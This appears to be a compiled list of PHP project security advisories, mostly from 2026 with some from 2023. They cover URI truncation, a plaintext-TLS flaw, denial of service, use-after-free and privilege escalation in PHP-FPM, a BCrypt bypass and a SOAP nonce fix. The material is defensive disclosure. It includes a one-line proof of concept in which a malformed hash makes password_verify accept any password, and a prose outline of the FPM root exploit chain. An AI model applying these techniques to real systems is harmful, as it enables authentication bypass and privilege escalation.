PHP's RFC 3986 URI implementation can return an incorrect string when a very large URI is converted back to text. An application that accepts attacker-controlled URI data and has enough memory to process it may receive a truncated or invalid URI instead of an error. Processing these inputs can also exhaust memory or terminate the PHP process.

This affects the `Uri\Rfc3986\Uri` class introduced in PHP 8.5.0. The legacy `parse_url()` function and the separate `Uri\WhatWg\Url` implementation are not affected by this issue.

### Details

PHP uses the uriparser library to convert an RFC 3986 URI back to text. The vulnerable implementation does not correctly handle the library's output-size limit or errors returned while calculating or writing the result.

For a URI whose string representation is exactly 2,147,483,647 bytes, PHP overflows the size calculation when it reserves space for the terminating byte. The conversion then fails, but PHP can still return the allocated string as a successful result. With longer URIs, PHP can use an incomplete length calculation and return only part of the URI.

Testing on a normal, non-debug PHP build confirmed that `toString()` and `toRawString()` could return a 2,147,483,647-byte string containing zeroes. A URI one byte longer returned only its `a://b/` prefix. Other operations that convert an RFC 3986 URI to text can reach the same implementation.

The defect is in PHP's handling of uriparser's size limit and return values. Updating uriparser alone does not correct it. Correct handling requires PHP to reject a representation that cannot fit the library's supported output size and report a conversion error instead of returning an invalid string.

### Impact

Exploitation requires an application to pass attacker-controlled URI data large enough to reach the approximately 2 GiB boundary to an affected operation. The PHP process must also have enough memory to construct and process the URI. Normal application-level URI length limits prevent the demonstrated inputs from reaching this condition.

An application that trusts the resulting string may make an incorrect comparison, validation or routing decision, or store an incomplete URI. The large allocations can also exhaust the request's memory allowance. In the tested development build, exceeding the soft memory limit produced a memory-exhaustion error; exceeding the hard limit immediately terminated the PHP process. This can temporarily reduce service capacity.

The allocations remain subject to PHP's memory-limit checks. A memory-limit bypass was not observed. The tests also did not establish disclosure of data from other requests: the large result allocation used fresh operating-system memory and contained zeroes. Arbitrary code execution and broader confidentiality or integrity impact have not been demonstrated.

### Affected versions

The affected code was introduced in PHP 8.5.0 together with the `Uri\Rfc3986\Uri` class. PHP 8.4 and earlier do not contain the URI extension and are not affected.

### Mitigation

Upgrade to the fixed release for your PHP branch when it becomes available. Until then, enforce an appropriate byte-length limit on untrusted URI input before passing it to the affected APIs. Keep the limit well below 2 GiB and account for operations that build or resolve a URI from multiple components. Retain an appropriate PHP memory limit, but do not rely on memory exhaustion as a substitute for validating URI lengths.


## GHSA-f6gg-rchx-xw8j — Mixed-case HTTPS and FTPS URLs can expose data in plaintext
- CVE: CVE-2026-128064 | Severity: high | CVSS: None `None` | CWE: CWE-319
- Published: 2026-11-19T14:06:12Z | URL: https://github.com/php/php-src/security/advisories/GHSA-f6gg-rchx-xw8j
- Affected php/ext-standard: vulnerable < 8.2.36 patched 8.2.36
- Affected php/ext-standard: vulnerable >= 8.3.0, < 8.3.37 patched 8.3.37
- Affected php/ext-standard: vulnerable >= 8.4.0, < 8.4.28 patched 8.4.28
- Affected php/ext-standard: vulnerable >= 8.5.0, < 8.5.13 patched 8.5.13
- Credits: Kushalkhemka, skigeek16, Shalistera, offset7, bukka

### Summary

PHP's HTTP and FTP stream wrappers can send data without encryption when an HTTPS or FTPS URL has an uppercase `S` in its scheme, for example `HTTPS://`, `httpS://` or `FTPS://`. Applications using `file_get_contents()`, `fopen()` or other stream functions may therefore expose passwords, authentication tokens, request bodies or transferred files to an attacker able to observe the network traffic.

### Details

The stream wrappers recognise URL schemes without regard to case, but the decision to enable TLS checks for a lowercase `s` at a fixed position. A URL that passes an application's case-insensitive HTTPS or FTPS validation can consequently use the unencrypted HTTP or FTP transport.

The HTTP issue also applies to redirect targets. For example, a `307` redirect from a valid HTTPS connection to an uppercase `HTTPS://` URL can cause the preserved POST body and any retained authentication headers to be sent in cleartext. A request can disclose data even if the destination rejects the unexpected plaintext connection.

The fix determines whether TLS is required by comparing the complete scheme case-insensitively. It covers both the HTTP and FTP stream wrappers.

### Impact

An attacker who can observe an affected connection can read the data that the application expected TLS to protect. This can include Basic authentication credentials, bearer tokens, cookies, sensitive POST data, FTP login credentials and file contents. Exploitation requires an affected URL to reach a stream wrapper, either directly or through a redirect, and access to the resulting network traffic. The impact depends on the data being transferred. disclosure of credentials or other highly sensitive data can have a serious confidentiality impact.

### Affected versions

Mixed-case URLs passed by an application have been affected since PHP 5.2.0, and redirects to a mixed-case URL since PHP 4.3.0. This is based on code inspection.

### Mitigation

Upgrade to the fixed release for your PHP branch when it becomes available. As a temporary workaround, ensure that HTTPS and FTPS URL schemes are written in lowercase before passing them to a stream function. If HTTP redirects are allowed, disable automatic redirects and validate and normalise every redirect target before following it. Normalising only the initial URL does not protect requests that follow redirects automatically.


## GHSA-mmf9-xm3v-hg2x — Denial of service through folded HTTP response headers
- CVE: CVE-2026-127960 | Severity: high | CVSS: None `None` | CWE: CWE-400, CWE-407
- Published: 2026-11-19T14:06:08Z | URL: https://github.com/php/php-src/security/advisories/GHSA-mmf9-xm3v-hg2x
- Affected php/ext-standard: vulnerable >= 8.1.32, <= 8.1.34 patched None
- Affected php/ext-standard: vulnerable >= 8.2.28, < 8.2.36 patched 8.2.36
- Affected php/ext-standard: vulnerable >= 8.3.18, < 8.3.37 patched 8.3.37
- Affected php/ext-standard: vulnerable >= 8.4.5, < 8.4.28 patched 8.4.28
- Affected php/ext-standard: vulnerable >= 8.5.0, < 8.5.13 patched 8.5.13
- Credits: benzdeus, sphl, bukka, arnaud-lb

### Summary

A malicious HTTP server can cause PHP's built-in HTTP stream wrapper to consume excessive CPU while reading a response. Applications using `file_get_contents()`, `fopen()` or other stream functions to fetch an HTTP or HTTPS URL may become slow or unavailable if the response contains a header split across a large number of continuation lines.

### Details

When PHP receives a folded response header, it joins each continuation line to the accumulated header value. The vulnerable implementation allocates a new string and copies the entire value for every line. A response containing many short continuation lines therefore takes disproportionately more time to process as its size grows. PHP performs this work before returning the response body to the application.

This behaviour was introduced by the fix for GHSA-v8xr-gpvj-cx9g (CVE-2025-1217). The new fix accumulates the header in a growing buffer, avoiding a full copy for every continuation line while preserving the existing handling of folded headers.

### Impact

An attacker must control an HTTP response fetched by the application through PHP's built-in HTTP or HTTPS stream wrapper. Enabling `allow_url_fopen` alone does not make an application vulnerable to a remote attack. the attacker must also be able to trigger a suitable outbound request or influence a server that the application already contacts.

Repeated or concurrent requests can keep PHP workers busy and deny service to other users. Testing confirmed that two malicious responses could occupy both workers in a two-worker PHP-FPM pool and temporarily prevent an unrelated request from completing. The demonstrated impact is denial of service through excessive CPU consumption. No confidentiality or integrity impact was observed.

### Affected versions

The affected code was introduced by the fix for GHSA-v8xr-gpvj-cx9g, first released in PHP 8.1.32, 8.2.28, 8.3.19 and 8.4.5. Earlier versions are not affected.

### Mitigation

Upgrade to the fixed release for your PHP branch when it becomes available. Until then, restrict outbound requests to trusted destinations, including redirect targets. An egress proxy that enforces response-header size and count limits can reject malicious responses before PHP processes them. Request execution limits and PHP-FPM's `request_terminate_timeout` can limit how long workers remain occupied, but do not remove the vulnerable parsing behaviour.


## GHSA-2fjv-p558-g82m — Use-after-free via repopulation of last_fatal_error_backtrace global after shutdown
- CVE: CVE-2026-129182 | Severity: critical | CVSS: None `None` | CWE: CWE-416, CWE-459
- Published: 2026-11-19T14:06:04Z | URL: https://github.com/php/php-src/security/advisories/GHSA-2fjv-p558-g82m
- Affected php/engine: vulnerable >= 8.5.0, < 8.5.13 patched 8.5.13
- Credits: alexandre-daubois, n132, zeriyoshi, arnaud-lb, bukka, iluuu1994

### Summary

As part of CVE-2026-109619 (GHSA-6wmf-4rv5-p3rp), PHP 8.5.12 fixes a generic use-after-free of the `last_fatal_error_backtrace` global by clearing it during executor shutdown. Further scenarios have been discovered in which a fatal diagnostic during later shutdown work repopulates the global. The request heap is then released, and an early diagnostic in a subsequent request handled by the same worker can access the stale backtrace before normal executor initialization.

### Details

The backtrace can be recreated while PHP restores modified INI settings after executor cleanup:

- When `max_memory_limit` is specified in both the global and a path-specific configuration, restoring the global limit can fail if memory consumption still exceeds that limit. The resulting fatal error recreates the backtrace.
- When the global configuration specifies `zlib.output_compression=1`, and a path-specific configuration specifies `zlib.output_compression=0` and `output_handler=ob_gzhandler` (or another handler), restoring compression before restoring `output_handler` can raise a fatal configuration error because the two settings conflict.

Both shutdown cases are possible with PHP-FPM and mod_php. The `max_memory_limit` override requires administrative configuration. `.user.ini` can supply the zlib settings but cannot change `max_memory_limit`.

Exploitation also requires a diagnostic before executor initialization in a later request handled by the same worker. Apache per-directory configuration can provide this. FPM is conditionally exposed when the frontend sends a diagnostic-producing `PHP_VALUE` or `PHP_ADMIN_VALUE` FastCGI parameter. Ordinary FPM pool settings and `.user.ini` do not provide this early diagnostic.

The fix is generic: PHP no longer creates or consumes the fatal-error backtrace while the executor is inactive. This also covers other shutdown diagnostics that might recreate the same state.

### Impact

Successful exploitation can result in memory corruption and potentially full remote code execution (RCE), as in CVE-2026-109619 (GHSA-6wmf-4rv5-p3rp). The two restoration cases demonstrate heap use-after-free and worker crashes. RCE through these specific entry points has not been demonstrated.

### Affected versions

The affected global was introduced in PHP 8.5.0 by fatal error backtraces. The fix for CVE-2026-109619 in PHP 8.5.12 cleared it during executor shutdown but did not stop later shutdown work from setting it again, so every PHP 8.5 release before 8.5.13 is affected. PHP 8.4 and earlier do not contain the global and are not affected.

### Mitigation

Upgrade to PHP 8.5.13 when it becomes available. As a temporary workaround, disable fatal-error backtraces administratively with `fatal_error_backtraces=0` and restart all workers. Ensure that request-specific configuration cannot re-enable the setting.


## GHSA-g3vh-838c-65v7 — Use-after-free after interrupted session shutdown
- CVE: CVE-2026-129481 | Severity: critical | CVSS: None `None` | CWE: CWE-416, CWE-459
- Published: 2026-11-19T14:06:00Z | URL: https://github.com/php/php-src/security/advisories/GHSA-g3vh-838c-65v7
- Affected php/ext-session: vulnerable >= 8.3.0, < 8.3.37 patched 8.3.37
- Affected php/ext-session: vulnerable >= 8.4.0, < 8.4.28 patched 8.4.28
- Affected php/ext-session: vulnerable >= 8.5.0, < 8.5.13 patched 8.5.13
- Credits: TarPeg007, bryans3c, arnaud-lb, bukka, iluuu1994

### Summary

PHP can retain a pointer to a script filename after session shutdown is interrupted and the request memory has been released. A later request handled by the same worker can then release the stale string, causing a heap use-after-free.

This is an incomplete fix for CVE-2026-109619 (GHSA-6wmf-4rv5-p3rp). It affects PHP 8.3 and later. PHP 8.2 does not contain the affected session filename field.

### Details

When a session starts, PHP records the executing script's filename in an internal global variable. Session shutdown normally releases this string, but it destroys the session variables first. That destruction can invoke application callbacks, including a user-defined stream wrapper's `stream_close()` method.

A fatal error in such a callback can abort session shutdown before the filename is released or cleared. PHP catches the bailout and continues shutting down the request. The request heap is then freed while the worker still retains the filename pointer.

The next request's session initialization does not reset this field. Starting another session can release the stale string, and ordinary session-module shutdown can also reach it even when the next script does not call any session functions. The requests must reach the same worker, but they do not need to belong to the same user or session.

The reported reproducer uses PHP-FPM with OPcache disabled and a stream resource held in the session. Its close callback raises a fatal error during cleanup. A subsequent request then reaches the freed filename. The report confirms the use-after-free on PHP 8.4.27 and 8.5.12. PHP 8.3.36 contains the same vulnerable code.

Unlike the early-error and upload-progress cases in the original advisory, this path does not require a diagnostic-producing FastCGI parameter or session upload progress.

### Impact

An attacker who can cause an application's session cleanup to fail in this way may corrupt memory or crash a reused PHP worker. The use-after-free could potentially lead to remote code execution, but code execution through this specific field has not been demonstrated. Authentication requirements depend on the application path that reaches the failing cleanup.

The demonstrated configuration has OPcache disabled, so the recorded filename belongs to the request heap. A filename retained in persistent OPcache memory does not produce the same dangling pointer. Exploitability depends on how the affected script was loaded and whether its filename is request-owned.

### Affected versions

The affected field was introduced in PHP 8.3.0, when `session_start()` began recording the file and line where a session was started in order to report them in the notice about an already active session. PHP 8.2 and earlier do not contain the field and are not affected.

### Mitigation

Upgrade to the fixed release for your PHP branch when it becomes available. The fix clears the recorded session filename and line number during session initialization. It also terminates the PHP process if a module's request-shutdown handler bails out, preventing the process from handling another request with only partially cleaned-up state.

Until the update is available, avoid fatal errors in callbacks reached during session cleanup. For PHP-FPM, setting `pm.max_requests=1` and restarting the workers prevents the demonstrated sequence from reaching a second request in the same worker, at a performance cost.

Disabling session upload progress does not address this path. Enabling OPcache alone is not a reliable mitigation because scripts can still execute without being cached.


## GHSA-jm4m-qfqx-967m — PHP-FPM epoll use-after-free can lead to local privilege escalation
- CVE: CVE-2026-129291 | Severity: high | CVSS: None `None` | CWE: CWE-416
- Published: 2026-11-19T14:05:55Z | URL: https://github.com/php/php-src/security/advisories/GHSA-jm4m-qfqx-967m
- Affected php/sapi-fpm: vulnerable >= 8.1.20, <= 8.1.34 patched None
- Affected php/sapi-fpm: vulnerable >= 8.2.7, < 8.2.36 patched 8.2.36
- Affected php/sapi-fpm: vulnerable >= 8.3.0, < 8.3.37 patched 8.3.37
- Affected php/sapi-fpm: vulnerable >= 8.4.0, < 8.4.28 patched 8.4.28
- Affected php/sapi-fpm: vulnerable >= 8.5.0, < 8.5.13 patched 8.5.13
- Credits: thomas-chauchefoin-tob, ndossche, bukka

### Summary

PHP-FPM can dispatch an epoll event that refers to a freed worker record when worker output capture is enabled. An attacker who can execute PHP code in an unprivileged FPM worker can exploit this use-after-free to execute commands with the privileges of the FPM master, which commonly runs as root.

### Details

When `catch_workers_output` is enabled, the FPM master monitors pipes connected to worker stdout and stderr. The epoll registrations store pointers to event structures embedded in the corresponding worker record.

When a worker exits, `fpm_child_close()` attempts to drain its output pipes. If a helper process still holds a pipe's write end open, the read can return `EAGAIN` instead of reaching EOF. In this case, the master closes the pipe's read descriptor without first removing its event or invalidating the descriptor number stored in the worker record. Cleanup of that record is deferred for one second.

An attacker can stop a newly forked sibling after it drops to the pool user but before it closes inherited descriptors. The stopped sibling retains the original pipe readers and epoll descriptor, keeping the original watch alive after the master closes its own descriptors. The delayed cleanup can then use a descriptor number that has already been reused, removing the wrong watch or failing to remove the original one before freeing the worker record. A subsequent write to the old pipe makes epoll return a pointer into the freed record.

The master passes that pointer to `fpm_event_fire()`, which reads and calls the event callback. The demonstrated exploit uses the stale output callback to write through a freed logging buffer, corrupt the allocator's free list, and replace the callback with a function that executes a command. Root command execution was reproduced from a `www-data` worker against unmodified PHP 8.5.12 Docker images on Linux arm64 and x86-64. The exploit is dependent on memory layout and process timing. Curl and OPcache were used to obtain memory addresses for the demonstrated chain; they are not required to trigger the underlying epoll use-after-free.

The affected delayed-cleanup path was introduced in PHP 8.1.20 and 8.2.7. The fix unregisters each stdio event while its original descriptor is still valid, closes the descriptor, and sets the stored descriptor to `-1` so that delayed cleanup cannot act on it again.

### Impact

Exploitation requires local code execution in an FPM worker, an affected pool with `catch_workers_output` enabled, the epoll event backend, and the ability to manipulate worker lifetimes and retain inherited pipe descriptors. A root FPM master permits escalation from the pool user to root. If the master runs as an unprivileged user, successful exploitation is limited to that user's privileges. In a container, this grants the master's container privileges and does not by itself establish a container escape.

The underlying descriptor-lifetime error can also close another worker's reused descriptor, disrupt logging or request handling, cause repeated worker respawns, or crash the master. Common affected configurations include the official PHP-FPM Docker images, which enable worker output capture. The default PHP-FPM setting outside such configurations is `catch_workers_output = no`.

### Affected versions

The affected delayed-cleanup path was introduced by the fix for GH-10461, first released in PHP 8.1.20 and 8.2.7.

### Mitigation

Upgrade to the fixed release for your PHP branch when it becomes available. As a temporary workaround, disable `catch_workers_output` in affected pools. Running the FPM master without root limits the privileges obtainable through this vulnerability, but does not correct the use-after-free. Disabling Curl or OPcache only removes parts of the demonstrated exploit chain and should not be treated as a complete mitigation.


## GHSA-54hq-v5wp-fqgv — DoS vulnerability when parsing multipart request body
- CVE: CVE-2023-0662 | Severity: high | CVSS: 7.5 `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` | CWE: CWE-400, CWE-779
- Published: 2023-02-15T20:32:24Z | URL: https://github.com/php/php-src/security/advisories/GHSA-54hq-v5wp-fqgv
- Affected php/PHP: vulnerable <=8.0.27 patched 8.0.28
- Affected php/PHP: vulnerable >=8.1.0, <=8.1.15 patched 8.1.16
- Affected php/PHP: vulnerable >=8.2.0, <=8.2.2 patched 8.2.3
- Credits: das7pad

### Summary

The request body parsing in PHP allows any unauthenticated attacker to consume
 a large amount of CPU time and trigger excessive logging.

### Details

The multipart body parser processes an unlimited number of file parts.
The multipart body parser processes an unlimited number of field parts.
The multipart body parser emits an unbound number of warning messages.

### Impact

This is a remote unauthenticated Denial of Service vulnerability.

The default/production configuration is affected by this vulnerability.

The large amount of CPU time required for processing requests can block all
 available worker processes and significantly delay or slow down the processing
 of legitimate user requests.
The large volume of warning messages can wear down the disk and fill it up.
Complete DoS is achievable by sending many concurrent multipart requests in a
 loop.

PHP parses the request body before invoking any application scripts.
This vulnerability affects all PHP websites that accept POST request bodies
 (`post_max_size` set to a value greater than zero, the default value is 8MB).

As a mitigation, users can decrease `post_max_size` close to zero. This will
 render most websites non-interactive and/or break file uploads.


## GHSA-7fj2-8x79-rjf4 — BCrypt hashes erroneously validate if the salt is cut short by `$`
- CVE: CVE-2023-0567 | Severity: low | CVSS: None `None` | CWE: 
- Published: 2023-02-15T20:37:12Z | URL: https://github.com/php/php-src/security/advisories/GHSA-7fj2-8x79-rjf4
- Affected php/: vulnerable < 8.0.28 patched 8.0.28
- Affected php/: vulnerable < 8.1.16 patched 8.1.16
- Affected php/: vulnerable < 8.2.3 patched 8.2.3
- Credits: TimWolla

### Summary

Malformatted BCrypt hashes that include a `$` within their salt part will trigger a buffer overread and may erroneously validate any password as valid.


### Details

Example:

```php
<?php
var_dump(password_verify("foo", '$2y$04$00000000$')); // bool(true)
?>
```

This issue is caused by a PHP specific modification to the crypt_blowfish implementation that is fittingly named “PHP hack”:

https://github.com/php/php-src/blob/2740920a392c043b034e2f0e41d819549836712a/ext/standard/crypt_blowfish.c#L374

The “hack” will allow a salt that is cut short by `$` to be detected as valid and allowing it to proceed with the algorithm. At the end the original `setting`, which is properly NUL terminated, will be copied into the output buffer:

https://github.com/php/php-src/blob/2740920a392c043b034e2f0e41d819549836712a/ext/standard/crypt_blowfish.c#L763

which is then used to initialize the returned `zend_string` by leveraging `strlen()` and thus cutting the string short after the `setting`:

https://github.com/php/php-src/blob/2740920a392c043b034e2f0e41d819549836712a/ext/standard/crypt.c#L137

… thus returning the original input.

Furthermore a buffer overread of the `setting` input may be triggered when copying the `setting` into the output buffer, because the `memcpy` uses fixed sizes, even if the `setting` might be too short:

https://github.com/php/php-src/blob/2740920a392c043b034e2f0e41d819549836712a/ext/standard/crypt_blowfish.c#L763

### Suggested Fix

The suggested fix would be removing the “PHP Hack” and thus the differences between PHP's crypt_blowfish and Openwall’s implementation which is the basis of PHP’s implementation.

The “PHP Hack” exists since the very first version of PHP’s own crypt_blowfish implementation and no clear reasoning is given for its existence in the commentary or commit history. In any case such a hash is not a valid BCrypt hash and it is not generated by `password_hash()`, which is the recommended password hashing API in PHP.

While this technically might break backwards compatibility with existing users, the fact that these hashes are never generated by `password_hash()`, are not accepted by other implementations of BCrypt and introduce possible security vulnerabilities in applications, they should be rejected in every supported PHP version.

### PoC

Running the following in valgrind:

```php
<?php
var_dump(password_verify("foo", '$2y$04$00000000$')); // bool(true)
?>
```

results in:
```
==423829== Memcheck, a memory error detector
==423829== Copyright (C) 2002-2017, and GNU GPL'd, by Julian Seward et al.
==423829== Using Valgrind-3.15.0 and LibVEX; rerun with -h for copyright info
==423829== Command: sapi/cli/php test3.php
==423829== 
==423829== Invalid read of size 2
==423829==    at 0x4840240: memcpy@GLIBC_2.2.5 (in /usr/lib/x86_64-linux-gnu/valgrind/vgpreload_memcheck-amd64-linux.so)
==423829==    by 0x591BE9: BF_crypt (crypt_blowfish.c:763)
==423829==    by 0x591DAD: php_crypt_blowfish_rn (crypt_blowfish.c:830)
==423829==    by 0x5D76BC: php_crypt (crypt.c:143)
==423829==    by 0x68CC98: php_password_bcrypt_verify (password.c:157)
==423829==    by 0x68DD3C: zif_password_verify (password.c:635)
==423829==    by 0x7A58C1: ZEND_DO_ICALL_SPEC_RETVAL_USED_HANDLER (zend_vm_execute.h:1295)
==423829==    by 0x81F2AF: execute_ex (zend_vm_execute.h:55163)
==423829==    by 0x824B54: zend_execute (zend_vm_execute.h:59523)
==423829==    by 0x769201: zend_execute_scripts (zend.c:1694)
==423829==    by 0x6B0B56: php_execute_script (main.c:2545)
==423829==    by 0x869719: do_cli (php_cli.c:949)
==423829==  Address 0x704da90 is 0 bytes after a block of size 48 alloc'd
==423829==    at 0x483B7F3: malloc (in /usr/lib/x86_64-linux-gnu/valgrind/vgpreload_memcheck-amd64-linux.so)
==423829==    by 0x7286E6: __zend_malloc (zend_alloc.c:3056)
==423829==    by 0x726FFF: _malloc_custom (zend_alloc.c:2418)
==423829==    by 0x7271C0: _emalloc (zend_alloc.c:2537)
==423829==    by 0x840E4B: zend_string_alloc (zend_string.h:144)
==423829==    by 0x840EBE: zend_string_init (zend_string.h:166)
==423829==    by 0x841BCB: zend_new_interned_string_request (zend_string.c:245)
==423829==    by 0x72B5E9: zval_make_interned_string (zend_compile.c:514)
==423829==    by 0x72B664: zend_insert_literal (zend_compile.c:526)
==423829==    by 0x72B7EC: zend_add_literal (zend_compile.c:547)
==423829==    by 0x72FC82: zend_emit_op (zend_compile.c:2054)
==423829==    by 0x73380D: zend_compile_args (zend_compile.c:3516)
==423829== 
==423829== Invalid read of size 1
==423829==    at 0x591BF5: BF_crypt (crypt_blowfish.c:765)
==423829==    by 0x591DAD: php_crypt_blowfish_rn (crypt_blowfish.c:830)
==423829==    by 0x5D76BC: php_crypt (crypt.c:143)
==423829==    by 0x68CC98: php_password_bcrypt_verify (password.c:157)
==423829==    by 0x68DD3C: zif_password_verify (password.c:635)
==423829==    by 0x7A58C1: ZEND_DO_ICALL_SPEC_RETVAL_USED_HANDLER (zend_vm_execute.h:1295)
==423829==    by 0x81F2AF: execute_ex (zend_vm_execute.h:55163)
==423829==    by 0x824B54: zend_execute (zend_vm_execute.h:59523)
==423829==    by 0x769201: zend_execute_scripts (zend.c:1694)
==423829==    by 0x6B0B56: php_execute_script (main.c:2545)
==423829==    by 0x869719: do_cli (php_cli.c:949)
==423829==    by 0x86A950: main (php_cli.c:1337)
==423829==  Address 0x704da94 is 4 bytes after a block of size 48 alloc'd
==423829==    at 0x483B7F3: malloc (in /usr/lib/x86_64-linux-gnu/valgrind/vgpreload_memcheck-amd64-linux.so)
==423829==    by 0x7286E6: __zend_malloc (zend_alloc.c:3056)
==423829==    by 0x726FFF: _malloc_custom (zend_alloc.c:2418)
==423829==    by 0x7271C0: _emalloc (zend_alloc.c:2537)
==423829==    by 0x840E4B: zend_string_alloc (zend_string.h:144)
==423829==    by 0x840EBE: zend_string_init (zend_string.h:166)
==423829==    by 0x841BCB: zend_new_interned_string_request (zend_string.c:245)
==423829==    by 0x72B5E9: zval_make_interned_string (zend_compile.c:514)
==423829==    by 0x72B664: zend_insert_literal (zend_compile.c:526)
==423829==    by 0x72B7EC: zend_add_literal (zend_compile.c:547)
==423829==    by 0x72FC82: zend_emit_op (zend_compile.c:2054)
==423829==    by 0x73380D: zend_compile_args (zend_compile.c:3516)
==423829== 
bool(true)
==423829== 
==423829== HEAP SUMMARY:
==423829==     in use at exit: 1,094 bytes in 20 blocks
==423829==   total heap usage: 15,723 allocs, 15,703 frees, 2,766,336 bytes allocated
==423829== 
==423829== LEAK SUMMARY:
==423829==    definitely lost: 0 bytes in 0 blocks
==423829==    indirectly lost: 0 bytes in 0 blocks
==423829==      possibly lost: 0 bytes in 0 blocks
==423829==    still reachable: 1,094 bytes in 20 blocks
==423829==         suppressed: 0 bytes in 0 blocks
==423829== Rerun with --leak-check=full to see details of leaked memory
==423829== 
==423829== For lists of detected and suppressed errors, rerun with: -s
==423829== ERROR SUMMARY: 3 errors from 2 contexts (suppressed: 0 from 0)
```

### Impact

Applications that validate passwords with malformed or untrusted hashes might be affected by returning every password as valid for affected hashes.

## GHSA-76gg-c692-v2mw — Missing error check and insufficient random bytes in HTTP Digest authentication for SOAP
- CVE: CVE-2023-3247 | Severity: low | CVSS: None `None` | CWE: CWE-252, CWE-334
- Published: 2023-06-12T14:20:53Z | URL: https://github.com/php/php-src/security/advisories/GHSA-76gg-c692-v2mw
- Affected /: vulnerable < 8.0.29 patched 8.0.29
- Affected /: vulnerable < 8.1.20 patched 8.1.20
- Affected /: vulnerable < 8.2.7 patched 8.2.7
- Credits: ndossche, TimWolla

**This report was co-authored by @timwolla**

### Summary

The random byte generation function used in the SOAP HTTP Digest authentication code is not checked for failure. This can result in a stack information leak. Furthermore, there's an insufficient number of random bytes used.

### Details

Context: https://github.com/php/php-src/blob/af809ef028e1e3ed59284e2506cab0f275b55d8e/ext/soap/php_http.c#L664-L671

If `php_random_bytes_throw` fails, the nonce will be uninitialized, but
still sent to the server. The client nonce is intended to protect
against a malicious server. See section 5.10 and 5.12 of [RFC 7616](https://www.rfc-editor.org/rfc/rfc7616),
and bullet point 2 below.

Tim pointed out that even though it's the MD5 of the nonce that gets sent,
enumerating 31 bits is trivial. So we have still a stack information leak
of 31 bits.

Furthermore, Tim found the following issues:
* The small size of cnonce might cause the server to erroneously reject
  a request due to a repeated (cnonce, nc) pair. As per the birthday
  problem 31 bits of randomness will return a duplication with 50%
  chance after less than 55000 requests and nc always starts counting at 1.
* The cnonce is intended to protect the client and password against a
  malicious server that returns a constant server nonce where the server
  precomputed a rainbow table between passwords and correct client response.
  As storage is fairly cheap, a server could precompute the client responses
  for (a subset of) client nonces and still have a chance of reversing the
  client response with the same probability as the cnonce duplication.

  Precomputing the rainbow table for all 2^31 cnonces increases the rainbow
  table size by factor 2 billion, which is infeasible. But precomputing it
  for 2^14 cnonces only increases the table size by factor 16k and the server
  would still have a 10% chance of successfully reversing a password with a
  single client request.

### PoC

We do not have a proof-of-concept.

### Impact

The weak randomness affects applications that use SOAP with HTTP Digest authentication against a possibly malicious server over HTTP. The stack information leak applies to both HTTP and HTTPS, but is only a few bytes.

### Proposed patch

This patch fixes the issues by increasing the nonce size, and checking
the return value of php_random_bytes_throw(). In the process we also get
rid of the MD5 hashing of the nonce.

```diff
From f26fcd3a152a5c6b2d140cb35a5040671696f6e1 Mon Sep 17 00:00:00 2001
From: Niels Dossche <7771979+nielsdos@users.noreply.github.com>
Date: Sun, 16 Apr 2023 15:05:03 +0200
Subject: [PATCH] Fix missing randomness check and insufficient random bytes
 for SOAP HTTP Digest
MIME-Version: 1.0
Content-Type: text/plain; charset=UTF-8
Content-Transfer-Encoding: 8bit

If php_random_bytes_throw fails, the nonce will be uninitialized, but
still sent to the server. The client nonce is intended to protect
against a malicious server. See section 5.10 and 5.12 of RFC 7616 [1],
and bullet point 2 below.

Tim pointed out that even though it's the MD5 of the nonce that gets sent,
enumerating 31 bits is trivial. So we have still a stack information leak
of 31 bits.

Furthermore, Tim found the following issues:
* The small size of cnonce might cause the server to erroneously reject
  a request due to a repeated (cnonce, nc) pair. As per the birthday
  problem 31 bits of randomness will return a duplication with 50%
  chance after less than 55000 requests and nc always starts counting at 1.
* The cnonce is intended to protect the client and password against a
  malicious server that returns a constant server nonce where the server
  precomputed a rainbow table between passwords and correct client response.
  As storage is fairly cheap, a server could precompute the client responses
  for (a subset of) client nonces and still have a chance of reversing the
  client response with the same probability as the cnonce duplication.

  Precomputing the rainbow table for all 2^31 cnonces increases the rainbow
  table size by factor 2 billion, which is infeasible. But precomputing it
  for 2^14 cnonces only increases the table size by factor 16k and the server
  would still have a 10% chance of successfully reversing a password with a
  single client request.

This patch fixes the issues by increasing the nonce size, and checking
the return value of php_random_bytes_throw(). In the process we also get
rid of the MD5 hashing of the nonce.

[1] RFC 7616: https://www.rfc-editor.org/rfc/rfc7616

Co-authored-by: Tim Düsterhus <timwolla@php.net>
---
 ext/soap/php_http.c | 21 +++++++++++++--------
 1 file changed, 13 insertions(+), 8 deletions(-)

diff --git a/ext/soap/php_http.c b/ext/soap/php_http.c
index db3c97b647..a619949c69 100644
--- a/ext/soap/php_http.c
+++ b/ext/soap/php_http.c
@@ -657,18 +657,23 @@ try_again:
 			has_authorization = 1;
 			if (Z_TYPE_P(digest) == IS_ARRAY) {
 				char          HA1[33], HA2[33], response[33], cnonce[33], nc[9];
-				zend_long     nonce;
+				unsigned char nonce[16];
 				PHP_MD5_CTX   md5ctx;
 				unsigned char hash[16];
 
-				php_random_bytes_throw(&nonce, sizeof(nonce));
-				nonce &= 0x7fffffff;
+				if (UNEXPECTED(php_random_bytes_throw(&nonce, sizeof(nonce)) != SUCCESS)) {
+					ZEND_ASSERT(EG(exception));
+					php_stream_close(stream);
+					convert_to_null(Z_CLIENT_HTTPURL_P(this_ptr));
+					convert_to_null(Z_CLIENT_HTTPSOCKET_P(this_ptr));
+					convert_to_null(Z_CLIENT_USE_PROXY_P(this_ptr));
+					smart_str_free(&soap_headers_z);
+					smart_str_free(&soap_headers);
+					return FALSE;
+				}
 
-				PHP_MD5Init(&md5ctx);
-				snprintf(cnonce, sizeof(cnonce), ZEND_LONG_FMT, nonce);
-				PHP_MD5Update(&md5ctx, (unsigned char*)cnonce, strlen(cnonce));
-				PHP_MD5Final(hash, &md5ctx);
-				make_digest(cnonce, hash);
+				php_hash_bin2hex(cnonce, nonce, sizeof(nonce));
+				cnonce[32] = 0;
 
 				if ((tmp = zend_hash_str_find(Z_ARRVAL_P(digest), "nc", sizeof("nc")-1)) != NULL &&
 					Z_TYPE_P(tmp) == IS_LONG) {
-- 
2.40.0

```


## GHSA-3qrf-m4j2-pcrr — Security issue with external entity loading in XML without enabling it
- CVE: CVE-2023-3823 | Severity: high | CVSS: 8.6 `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:L` | CWE: CWE-611
- Published: 2023-08-05T04:14:38Z | URL: https://github.com/php/php-src/security/advisories/GHSA-3qrf-m4j2-pcrr
